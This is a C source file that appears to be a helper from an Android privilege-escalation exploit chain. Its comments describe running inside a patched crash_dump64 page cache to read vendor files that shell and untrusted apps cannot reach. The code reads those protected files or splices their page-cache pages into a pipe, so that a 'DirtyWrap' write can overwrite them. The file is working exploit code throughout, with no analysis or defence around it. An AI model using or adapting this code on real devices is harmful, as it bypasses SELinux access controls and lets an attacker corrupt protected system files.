// DWRoot: splicehelper with configurable length (extended from DFRoot's 16-byte version)
// Runs with crash_dump64's page cache patched to contain this code (crash_dump domain),
// which can read vendor_file-labeled files that shell/untrusted_app cannot.
//
// argv[1] = file offset (decimal)
// argv[2] = file path
// argv[3] = optional "r"  — read mode: write LEN bytes of file content to fd 0 (OUT_FD)
//           if absent     — splice mode: splice LEN bytes of file pages into fd 1 (PIPE_FD)
// argv[4] = optional length (decimal), default 16, maximum 16384
// Exit codes: 1=usage, 2=offset, 3=length, 4=mode, 5=open, 6=seek,
//             7=read, 8=output type, 9=write, 10=splice.
//
// NOTE for splice mode: splice(file -> pipe) moves the file's page-cache pages into
// the pipe without copying. The caller then splices pipe -> kTLS socket so the
// DirtyWrap cursor-wrap write lands on the file's pages.
#include <syscall.h>
#include <stdlib.h>
#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <limits.h>
#include <stdint.h>

#define OUT_FD  0
#define PIPE_FD 1

#ifndef SPLICE_F_MOVE
#define SPLICE_F_MOVE 1
#endif

/* off64_t already defined in sys/types.h */

extern long mysyscall1(unsigned long arg0, unsigned long nr);
extern long mysyscall3(unsigned long a0, unsigned long a1, unsigned long a2,
                       unsigned long nr);
extern long mysyscall6(unsigned long a0, unsigned long a1, unsigned long a2,
                       unsigned long a3, unsigned long a4, unsigned long a5,
                       unsigned long nr);

#define EXIT_USAGE          1
#define EXIT_BAD_OFFSET     2
#define EXIT_BAD_LENGTH     3
#define EXIT_BAD_MODE       4
#define EXIT_OPEN           5
#define EXIT_SEEK           6
#define EXIT_READ           7
#define EXIT_OUTPUT_TYPE    8
#define EXIT_WRITE          9
#define EXIT_SPLICE        10

static void die(int code) {
    mysyscall1((unsigned long)code, __NR_exit_group);
    for (;;) { }
}

static int parse_int(const char *s, unsigned long *out) {
    unsigned long val = 0;
    if (!s || !*s) return -1;
    while (*s) {
        unsigned int digit;
        if (*s < '0' || *s > '9') return -1;
        digit = (unsigned int)(*s - '0');
        if (val > (ULONG_MAX - digit) / 10) return -1;
        val = val * 10 + digit;
        s++;
    }
    *out = val;
    return 0;
}

static int streq(const char *a, const char *b) {
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == *b;
}

void start_c(void *argblock) {
    int argc = (int)*(long *)argblock;
    char **argv = (char **)argblock + 1;

    if (argc < 3 || argc > 5)
        die(EXIT_USAGE);

    unsigned long parsed_off;
    if (parse_int(argv[1], &parsed_off) < 0 || parsed_off > INT64_MAX)
        die(EXIT_BAD_OFFSET);
    off64_t off = (off64_t)parsed_off;
    char *target = argv[2];
    char *mode = (argc >= 4) ? argv[3] : (char *)0;
    if (mode && mode[0] && !streq(mode, "r"))
        die(EXIT_BAD_MODE);
    unsigned long len = 16;
    if (argc >= 5 && (parse_int(argv[4], &len) < 0 || len == 0 || len > 16384))
        die(EXIT_BAD_LENGTH);

    int file_fd = (int)mysyscall3(
        (unsigned long)AT_FDCWD,
        (unsigned long)target,
        (unsigned long)O_RDONLY,
        __NR_openat);
    if (file_fd < 0)
        die(EXIT_OPEN);

    if (mode && streq(mode, "r")) {
        /* Read mode: lseek to offset, read LEN bytes, write to OUT_FD */
        if (mysyscall3((unsigned long)file_fd, (unsigned long)off, SEEK_SET, __NR_lseek) != (long)off)
            die(EXIT_SEEK);
        unsigned char buf[16384];
        unsigned long done = 0;
        while (done < len) {
            long n = mysyscall3((unsigned long)file_fd, (unsigned long)(buf + done), len - done, __NR_read);
            if (n == -4) continue;
            if (n <= 0) die(EXIT_READ);
            done += (unsigned long)n;
        }
        if (mysyscall3(OUT_FD, 0, SEEK_CUR, __NR_lseek) != (long)-29L) /* ESPIPE: fd is a pipe */
            die(EXIT_OUTPUT_TYPE);
        done = 0;
        while (done < len) {
            long w = mysyscall3(OUT_FD, (unsigned long)(buf + done), len - done, __NR_write);
            if (w == -4) continue;
            if (w <= 0) die(EXIT_WRITE);
            done += (unsigned long)w;
        }
        die(0);
    }

    /* Splice mode: splice LEN bytes of file pages into PIPE_FD */
    unsigned long done = 0;
    while (done < len) {
        long ret = mysyscall6(
            (unsigned long)file_fd,
            (unsigned long)&off,
            PIPE_FD,
            (unsigned long)NULL,
            len - done,
            SPLICE_F_MOVE,
            __NR_splice);
        if (ret == -4) continue;
        if (ret <= 0) die(EXIT_SPLICE);
        done += (unsigned long)ret;
    }
    die(0);
}
